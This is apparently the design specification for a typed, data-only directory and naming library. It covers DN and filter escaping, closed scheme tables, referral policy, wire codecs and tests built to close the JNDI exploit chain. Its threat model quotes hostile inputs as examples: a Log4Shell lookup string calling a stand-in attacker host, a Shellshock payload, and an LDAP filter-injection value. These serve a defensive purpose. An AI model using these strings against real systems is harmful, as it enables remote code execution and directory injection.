# DIRECTORY SERVICES LIBRARY ($std::net::directory_services)

- **NOTE**: One function module for directory service name and filter handling. Source libraries merged: ldap3, python-ldap, Go `go-ldap`, Java `javax.naming` (JNDI: `javax.naming.ldap`, `javax.naming.directory`, `javax.naming.event`, `javax.naming.spi`), Rust `ldap3`, Active Directory helpers. The LDAP protocol (BER, bind, search) is a stub here. Snake_case, no brand names in identifiers.

## 1. Purpose and internals
Distinguished names (RFC 4514) are comma separated relative names `type=value`; `+` joins attributes of one relative name; special characters in values are escaped with a backslash (`, + \" \\ < > ; =`, a leading `#` or space, a trailing space) or as two hex digits. Search filters (RFC 4515) need `* ( ) \\` and NUL escaped as `\\XX` in assertion values (filter injection is the classic LDAP vulnerability: ldap3 `escape_filter_chars`, python-ldap `filter.escape_filter_chars`, JNDI `Filter` escaping rules).

## 2. Mapping
| Source | Vetra |
| :--- | :--- |
| `ldap3.utils.dn.parse_dn`, `ldap.dn.str2dn`, Go `ldap.ParseDN`, JNDI `LdapName`/`Rdn` | `dir_rdn_next(dn, &pos, attr, &attr_len, value, &value_len)` (one attribute per call, unescaped) |
| `ldap3.utils.conv.escape_filter_chars`, `ldap.filter.escape_filter_chars`, Go `ldap.EscapeFilter` | `dir_filter_escape(value, out, &len)` |
| `ldap.dn.escape_dn_chars`, `ldap3.utils.dn.escape_rdn`, Go `ldap.EscapeDN`, JNDI `Rdn.escapeValue` | `dir_dn_escape(value, out, &len)` |
| connections and binds (`Connection`, `bind`, `start_tls`), `search`, `add`, `modify`, `delete`, paged results, referrals, schema, controls, events (`javax.naming.event`), service provider interfaces, DNS based discovery, Active Directory attributes, name binding and lookup (`InitialContext`) | stubs (GAPS.md) |
## 3. Error band
`ERR_DIR_SYNTAX` 1, `ERR_DIR_FULL` 2, `ERR_DIR_END` 3.
## 4. Design in Vetra code format
```vetra
$fn:"dir_filter_escape"(&[uint8] v, &[uint8] out, &uint64 len) -> int64;
$trait DirectoryContext { $fn:"search"(&self, &[uint8] base, &[uint8] filter) -> Result[$list[Entry], DirError]; }   # later
```
## 5. Edge cases and notes
Always escape user input before placing it in a filter or DN. A multi-valued relative name is returned one attribute per call (the separator `+` is consumed like `,`; callers needing the grouping compare positions). Attribute types are returned as written (case is not folded). A hex pair wins over a single escaped character when both digits are hex.
## 6. Test plan
`tests/stdlib/misc_modules/directory_services_basic`: the RFC example name, escaped comma, plus separator, hex pairs, errors, filter and DN escapes, buffer full. Later: round trip of escape then parse for random values.

## Container adapters

The unified value container (`docs/conventions/unified-value-container-format.md`) is the common format for sending and storing the messages of this module. Part `container` adds adapters; the public API above is unchanged. Each record is one sequential struct: schema name (text), version (uint 1), then the fields. Decoding verifies the whole value with the limits of the receiver first; wrong schema, wrong field kind, truncation and trailing children are refused. Sealing and encryption use the envelope of the container (`seal_value`, `open_value`, `encrypt_value`, `decrypt_value` in `std/crypto/secure_transport`).

| Functions | Schema | Fields in order |
| :--- | :--- | :--- |
| `directory_services_container_entry_encode` / `_decode` | `directory_services_entry` version 1 | dn (text), attribute (text), value (bytes) |
| `directory_services_container_filter_encode` / `_decode` | `directory_services_filter` version 1 | filter_text (text) |

## 7. Safe naming and directory service: purpose and threat model (add-only)
The parts of section 7 to 22 add a typed, data-only naming context and directory context. A name maps to a VALUE that matches a declared schema. The service has no code loading, no remote class loading, no instantiation by a name found at run time, no expansion of a lookup written inside data, and no ambient network authority. The classes of exploits it closes are the ones of `docs/engines/memory-safety.md` section 18.11: a lookup string evaluated as code (the Log4Shell class: `${jndi:ldap://evil.xa/x}` in a log line or a name causes a remote object to be fetched and instantiated), an environment or header value used as code (the Shellshock class `() { :; }; /bin/sh`), insecure deserialization and implicit dispatch (`__proto__`, `constructor`, `then`), a trusted length field (the Heartbleed class), and request injection by CR and LF. The rules are `MSX-1` to `MSX-16` there; the rules of this library are `NS-1` to `NS-14` of section 15. Language side: names resolve at compile time against closed tables (`docs/conventions/struct,classes-and-functions.md` sections 30.3 to 30.8); callables travel by catalog name and hash only (`docs/platform/vvm/36-function-addresses-and-callable-transport.md`); values travel in the unified value container, sealed or encrypted with the envelope (`docs/conventions/unified-value-container-format.md`, `std/core/value_container_sealed`).

## 8. Name model
A name is text. Three forms exist, all strict, all bounded (`NAMING_LIMIT_*` in `naming_status`):
- **Composite name** (`composite_name`): components separated by `/`; `\` escapes `/`, `\` and `"`; a quoted run keeps `/` literal. The empty name has zero components. An empty component, `.` and `..` are refused (no traversal; federation is not written as `//`). At most 1024 bytes, 255 per component, 32 components. Every component is valid utf8 without control characters (NUL, CR, LF, C1, overlong forms and surrogates are `NAMING_ERR_INVALID_TEXT`). Functions: `composite_name_next/count/component/escape_component/append/normalize/equal/prefix/suffix/starts_with/ends_with/validate`.
- **Compound name** (`compound_name_*`): a distinguished name (RFC 4514): `compound_name_normalize` lower-cases types and values (ASCII), unescapes, validates (types are attribute descriptions or numeric OIDs; a `\0a` hex escape is refused) and escapes again; `compound_name_equal`, `compound_name_parent`; `dir_rdn_next`, `dir_dn_escape` of section 2 stay the primitives.
- **Url** `scheme://authority/path?query` (`authority_policy`): the scheme is looked up in a CLOSED table: `memory` 1, `local` 2, `dns` 3, `ldap` 4, `ldaps` 5, `file` 6, `registry` 7 (`naming_scheme_lookup`; an unknown scheme is `NAMING_ERR_SCHEME_UNKNOWN`; `rmi`, `iiop`, `jndi`, `http` do not exist). The authority is a host (letters, digits, `-`, `_`, `.`, or a bracketed address) and an optional port 1 to 65535; user information (`@`) is refused; `memory` and `local` take a label; `file` takes none. The characters `$ { } % \ " < > ^ ` | #`, space and every control byte are refused in a url, so `${jndi:ldap://evil.xa/x}` does not parse. A percent escape is not decoded (it is refused); a name that needs those bytes is passed to the context as a composite name, never inside a url.

## 9. Context and DirContext
The `memory` provider (`memory_context`, `memory_context.vtra`) is the reference; every provider has the same surface and passes the same conformance cases. The context is a struct over caller owned tables (nodes, byte store, attribute rows) and has no allocation. Names are relative to its root.

| Operation | Function | Result |
| :--- | :--- | :--- |
| lookup, lookup_link | `memory_context_lookup`, `_lookup_link` | kind (`MEMORY_KIND_BINDING`, `_CONTEXT`, `_LINK`), schema number, container bytes; the record is verified against the schema at every read |
| bind, rebind, unbind | `_bind`, `_rebind`, `_unbind` | bind refuses a bound name (`NAMING_ERR_ALREADY_BOUND`), a missing parent (`NOT_FOUND`), a parent that is not a context (`NOT_CONTEXT`), an unknown schema or a record that does not match (`SCHEMA_MISMATCH`); unbind of an unbound name is not an error |
| rename | `_rename` | refuses a bound target and a move under itself |
| list, list_bindings | `_list`, `_list_bindings` | cursor based (no enumeration object); the name is the escaped component |
| create_subcontext, destroy_subcontext | `_create_subcontext`, `_destroy_subcontext` | destroy refuses a context that is not empty |
| links | `_bind_link` | a link holds a composite name inside the same context; it is followed at most `link_depth` times (default 8, `NAMING_ERR_LINK_LOOP`); a url or `..` is refused |
| get_attributes, modify_attributes | `_get_attributes`, `_modify_attributes` | ADD, REPLACE, REMOVE (`ATTRIBUTE_OP_*`) |
| search | `_search_open`, `_search_next` | scopes `NAMING_SCOPE_OBJECT`, `_ONE_LEVEL`, `_SUBTREE`; count limit and step limit (the time limit of a clock is a step limit here); the filter is validated at open |
| schema | `_get_schema` | the schema number of a binding |
| events | `_subscribe`, `_unsubscribe` | section 12 |
| environment | `naming_environment_set` | section 13 |
Every change refuses from inside an event callback (`NAMING_ERR_REENTRANT`).

## 10. Attributes, filters, search
`attribute_set` holds rows (owner, identifier, value): an attribute with several values has several rows; identifiers are attribute descriptions compared with ASCII case folding; values are opaque bytes up to 4096 (`NAMING_LIMIT_VALUE`). Operations: put (a value is stored once), find, next (cursor), remove value, remove all, remove owner, modify, copy owner (`get_attributes` with an identifier list). `filter_match` parses RFC 4515 strictly and evaluates it against a set: and, or, not, equality, approximate, ordering, presence, substrings (initial, any, final, non-overlapping, in order), extensible match (`caseExactMatch`, `caseIgnoreMatch`; `:dn` and other rules give UNDEFINED), three valued logic as RFC 4511, values with `\XX` escapes. The text must be consumed exactly, at most 1024 bytes and 16 levels, at most 16 substring parts, values at most 480 bytes. Untrusted input is put into a filter only through `dir_filter_escape`; a test shows `*)(uid=*` stays one value.

## 11. Referrals
A referral is data: a url in a result. `referral_policy` has two values: `REFERRAL_FOLLOW_NEVER` (default: the urls are returned under the attribute `referral` of owner `DIRECTORY_OWNER_REFERRAL`, the status is `NAMING_ERR_REFERRAL`, nothing is contacted) and `REFERRAL_FOLLOW_SAME_AUTHORITY` (opt in: scheme, host and port equal the connection that returned it, the authority policy accepts it, depth below `max_depth` at most 8, and the target was not visited before in the operation: `NAMING_ERR_REFERRAL_LOOP`). The client follows on the same connection only (no new connection is opened by a referral). Urls after the chosen one in a round are counted as refused and the final status says some were not followed.

## 12. Events
`naming_events`: a listener row is a function value, a number, a kind mask, a scope and a target. Kinds: added, removed, renamed, changed. Scopes: object, one level, subtree. `subscribe` returns a number that holds slot and generation (a stale number never cancels a newer subscription). Events are delivered synchronously after the change; the event struct is valid for the call only; no reflection, no listener found by class name.

## 13. Provider table, environment, federation
`provider_table` is a closed table compiled in: `memory`, `directory_wire`, `dns` are built; `registry` and `file` are reserved rows (opening them is `NAMING_ERR_NOT_SUPPORTED`). There is no service-provider discovery, no class path scan and no `java.naming.factory.initial`: the provider is an enum number or a name looked up in the table when the environment is configured (`NAMING_ERR_PROVIDER_UNKNOWN`). The environment keys are a closed table (`provider`, `referral`, `referral_depth`, `count_limit`, `step_limit`, `link_depth`, `tls`); values are inert text parsed by the strict decimal parser or matched against fixed words; any other key is `NAMING_ERR_PROPERTY_UNKNOWN`. Federation is the choice of the provider by the url scheme through the table (`provider_table_for_scheme`); a binding never carries a provider or a class, so a name cannot lead from one provider into another without a url that passes the authority policy.

## 14. Binding schemas and value codecs
`binding_schema` replaces object and state factories. A schema is a row of a table built at configure time and then frozen: number (non zero, unique), name (snake case), version, and fields (kind text, bytes, uint, bool; bounds). A binding is (schema number, container record). The record is child 1 the schema name, child 2 the version, then the fields in order. `binding_schema_decode` fills plain data (`BindingValueField` rows: kind, number, offset and length into a caller buffer); it refuses a wrong name, version, kind, bound, a control character in a text field, trailing bytes and truncation. The schema is selected by the number given by the binder, never by a name read from the record. For remote bindings the encoded bytes are sealed (`value_container_seal_value`) or encrypted (`value_container_envelope_encrypt`); `tests/stdlib/directory_services/binding_sealed` flips every bit.

## 15. Security rules
- NS-1 Every lookup result is data (bytes, numbers, text); no result is executed, instantiated or looked up again.
- NS-2 No `${...}`, `$(...)`, `%xx`, `~` or backtick expansion in names, urls, values or filters; they are ordinary bytes of a component, a value or a filter, or refused as url bytes.
- NS-3 Names, urls, filters and attribute identifiers from outside go through `naming_text_valid`, `composite_name_*`, `naming_url_parse`, `filter_check`, `naming_attribute_id_valid`; CR, LF, NUL, C0, C1, overlong and surrogate bytes are refused.
- NS-4 Closed tables everywhere: schemes, providers, environment keys, schemas, event kinds, scopes. A runtime string never selects code.
- NS-5 Remote schemes (`dns`, `ldap`, `ldaps`) are denied unless the `AuthorityPolicy` that the caller passes in enables the scheme AND lists the exact host and port (no wildcard, no suffix). `authority_policy_deny_all` allows only `memory` and `local`. The policy is a capability value; there is no global.
- NS-6 TLS is required for remote schemes: `ldaps`, or `ldap` after StartTLS, unless the policy names the scheme in `cleartext_mask` (`NAMING_ERR_TLS_REQUIRED`). `dns` has no encrypted transport here and therefore needs the cleartext capability.
- NS-7 A bind with a name and an empty password (unauthenticated bind) is refused.
- NS-8 Every decoder compares a length with the bytes that remain before using it (subtraction form), consumes its input exactly, and bounds count, depth, size and steps (MSX-1, MSX-4, MSX-5).
- NS-9 DNS: the answer must carry the id and the question that were sent; compression pointers go strictly backwards; names are inert text of label characters; counts are bounded.
- NS-10 Referral policy of section 11; never contacts an unlisted authority.
- NS-11 Bindings are schema checked at bind and at read; sealed or encrypted for remote providers.
- NS-12 A change from inside a listener is refused; events carry data, not references to the context.
- NS-13 Errors are registered statuses (section 16); a failed operation changes nothing that a later operation can observe, except bytes appended to the store (not reachable).
- NS-14 No operation performs network, file or process access as a side effect of decoding or formatting (MSX-9); a transport is an interface value held by the client.

## 16. Error model
The codes are `NAMING_ERR_*` of `naming_status` (local values 4 to 30; 1 to 3 are the `DIR_ERR_*` codes of section 3): SYNTAX, FULL, END, NOT_FOUND, ALREADY_BOUND, NOT_CONTEXT, CONTEXT_NOT_EMPTY, SCHEMA_MISMATCH, SCHEME_UNKNOWN, AUTHORITY_DENIED, TLS_REQUIRED, LIMIT, REFERRAL, REFERRAL_LOOP, LINK_LOOP, PROVIDER_UNKNOWN, PROPERTY_UNKNOWN, INVALID_TEXT, WIRE_MALFORMED, WIRE_UNSUPPORTED, PROTOCOL, TRANSPORT, REENTRANT, ATTRIBUTE, DNS_MALFORMED, SERVER_RESULT (the server result code is in the client field `last_code`), NOT_SUPPORTED. They are registered in the registry of `docs/conventions/error-handling-and-diagnostics.md` by `build_registry.sh -w` (namespace 172 of the module).

## 17. Wire codecs (parts `directory_wire`, `dns_wire`)
`directory_wire`: BER encoding of the directory access protocol messages (RFC 4511): bind (simple), unbind, search request, entry, done, reference, the result family, extended request and response (StartTLS), add, delete, modify (one change). Writer with nested elements whose lengths take the shortest form; decoders return offsets (views). Canonical rules: single byte tags, shortest definite lengths, minimal integers, booleans `00` or `ff`, exact message fill, at most 65536 bytes, filter depth 16; SASL, critical controls and extensible filters in BER are `NAMING_ERR_WIRE_UNSUPPORTED`. The filter encoder and decoder round trip RFC 4515 text; a decoded value is always escaped, so decoded filter text cannot change structure. `dns_wire`: query encoding and bounded response decoding (section 15, NS-9), record data as text, mapping to attributes (`dns_wire_to_attributes`).

## 18. Client state machine (part `directory_client`)
Over a transport interface (`DirectoryTransport`: send, recv, upgrade function values, a number, a secure flag): open (policy check), start_tls, bind_simple, search, unbind. Results are collected in a caller attribute set (owner k = k-th entry, attribute `dn` plus its attributes). Bounds: `max_entries` (256), `max_messages` (1024), `max_total` bytes (1 MiB), the work buffer size; a bound closes the connection. A Linux socket transport over `sys_linux` is not built (deferred, section 22): the tests use an in-process fake server written in Vetra.

## 19. Mapping from the Java naming API
Every public type and member of `javax.naming.*` of the host JDK is listed in `std/net/directory_services/GAPS.md` with its status. Summary of the main rows:

| Java | Vetra | Status |
| :--- | :--- | :--- |
| `Context`, `InitialContext` | `memory_context_*`, `provider_table`, `memory_context_open_url` | subset |
| `DirContext`, `InitialDirContext` | `memory_context_get_attributes/_modify_attributes/_search_*` | subset |
| `Name`, `CompositeName`, `CompoundName`, `NameParser`, `LdapName`, `Rdn` | `composite_name_*`, `compound_name_*`, `dir_rdn_next`, `dir_dn_escape` | built / subset |
| `Attributes`, `Attribute`, `BasicAttributes`, `ModificationItem` | `attribute_set_*` | built |
| `SearchControls`, `SearchResult` | `SearchControls`, `memory_context_search_*` | subset |
| `NamingListener`, `EventContext`, `NamingEvent` | `naming_events`, `memory_context_subscribe` | built / subset |
| `LdapContext`, `StartTlsRequest`, `ExtendedRequest` | `directory_client_*`, `directory_wire_*` | subset |
| paged results, sort, manage referral controls, unsolicited notifications | | stub |
| `javax.naming.spi.*`, `Reference`, `Referenceable`, `RefAddr`, `ControlFactory`, `LdapDnsProvider` | | out of scope by design (section 20) |
| exceptions | `NAMING_ERR_*` | subset |

## 20. Out of scope by design
The service provider package and everything that selects code by a name found at run time: `InitialContextFactory` and its builder, `ObjectFactory`, `StateFactory`, `DirObjectFactory`, `DirStateFactory`, `NamingManager`, `DirectoryManager`, `Reference` and `RefAddr` (a reference carries a factory class name and urls from which classes are loaded: the remote class loading of the JNDI exploit chain), `ControlFactory`, `LdapDnsProvider` (service loader and DNS discovery without a policy), the properties `java.naming.factory.*` and `java.naming.factory.url.pkgs`, Java serialization of names and attributes, and cloning. A binding that must carry structured data uses a schema (section 14); a binding that must point at another entry uses a link (section 9).

## 21. Tests
`tests/stdlib/directory_services` (run with `run.sh`): `composite_name_basic` (composite and distinguished names, bounds), `policy_basic` (scheme table, urls, authority and referral policy, provider table, environment), `filter_basic` (RFC 4515 examples, three valued logic, bombs), `binding_schema_basic`, `binding_sealed` (seal and encrypt, every bit flip), `memory_context_basic` (conformance: bind, lookup, rebind, unbind, rename, list, links, attributes, search, events, urls), `directory_wire_basic` (BER vectors printed as hex and compared with the expectation made by a separate encoder, canonical rules, truncation and mutation runs), `dns_wire_basic` (vectors by a separate encoder, pointer loops, count bombs), `directory_client_basic` (in-process fake server: tls, bind, tiny chunk framing, referral cases, bombs), `inert_payloads` (the payload list in names, urls, distinguished names, attribute identifiers and values, filters, binding values, environment, dns names). `mutation.table` lists 25 source mutations that each must fail a named unit (`tests/tools/mutate_check.sh`).

## 22. Deferred
Linux socket transport and a server side loop; SASL, controls (paged results, sort, manage referral), extensible filters on the wire; schema introspection beyond the schema number; the `registry` provider (the loom module `sysdgn` exposes role numbers and no registry, so there is nothing to bind to); mount points between providers; compaction of the byte store; percent decoded urls; numeric ordering rules in filters; multi-valued relative names are normalized but not compared as sets.
